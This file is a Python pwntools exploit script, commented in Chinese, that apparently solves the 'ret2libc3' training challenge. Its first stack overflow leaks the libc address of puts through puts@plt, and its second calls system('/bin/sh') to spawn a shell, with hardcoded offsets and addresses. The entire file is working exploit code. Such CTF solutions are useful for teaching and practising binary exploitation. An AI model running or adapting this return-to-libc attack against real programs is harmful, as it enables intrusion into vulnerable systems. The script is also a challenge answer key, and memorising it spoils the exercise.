#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc3：二进制里既没有 system，也没有 "/bin/sh"。
第一次溢出用 puts(puts@got) 泄露 libc 中 puts 的地址并返回 main，
算出 libc 基址后再溢出调用 system("/bin/sh")。

  puts@plt = 0x08048460
  puts@got = 0x0804a018
  main     = 0x08048618
"""
import os
import sys

from pwn import ELF, context, log, p32, u32

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import i386_libc, start, verify_shell  # noqa: E402

OFFSET = 0x70          # 第一次溢出
OFFSET_MAIN2 = 0x68    # 经 puts 返回到 main 后，ebp 对齐不同，偏移变 104


def main():
    context.log_level = "info"
    elf = ELF("./bin/ret2libc3", checksec=False)
    libc = ELF(i386_libc(), checksec=False)
    puts_plt = elf.plt["puts"]
    puts_got = elf.got["puts"]
    main_addr = elf.symbols["main"]
    log.info("puts@plt=%#x puts@got=%#x main=%#x", puts_plt, puts_got, main_addr)

    p = start("ret2libc3", "ret2libc3")
    p.recvuntil(b"Can you find it !?")

    stage1 = b"A" * OFFSET + p32(puts_plt) + p32(main_addr) + p32(puts_got)
    p.sendline(stage1)
    puts_addr = u32(p.recvn(4))
    libc_base = puts_addr - libc.symbols["puts"]
    system_addr = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh\x00"))
    log.info("puts=%#x libc_base=%#x system=%#x binsh=%#x",
             puts_addr, libc_base, system_addr, binsh)

    p.recvuntil(b"Can you find it !?")
    stage2 = b"A" * OFFSET_MAIN2 + p32(system_addr) + p32(0xDEADBEEF) + p32(binsh)
    p.sendline(stage2)
    ok = verify_shell(p, "PWNED_ret2libc3")
    log.success("ret2libc3 %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
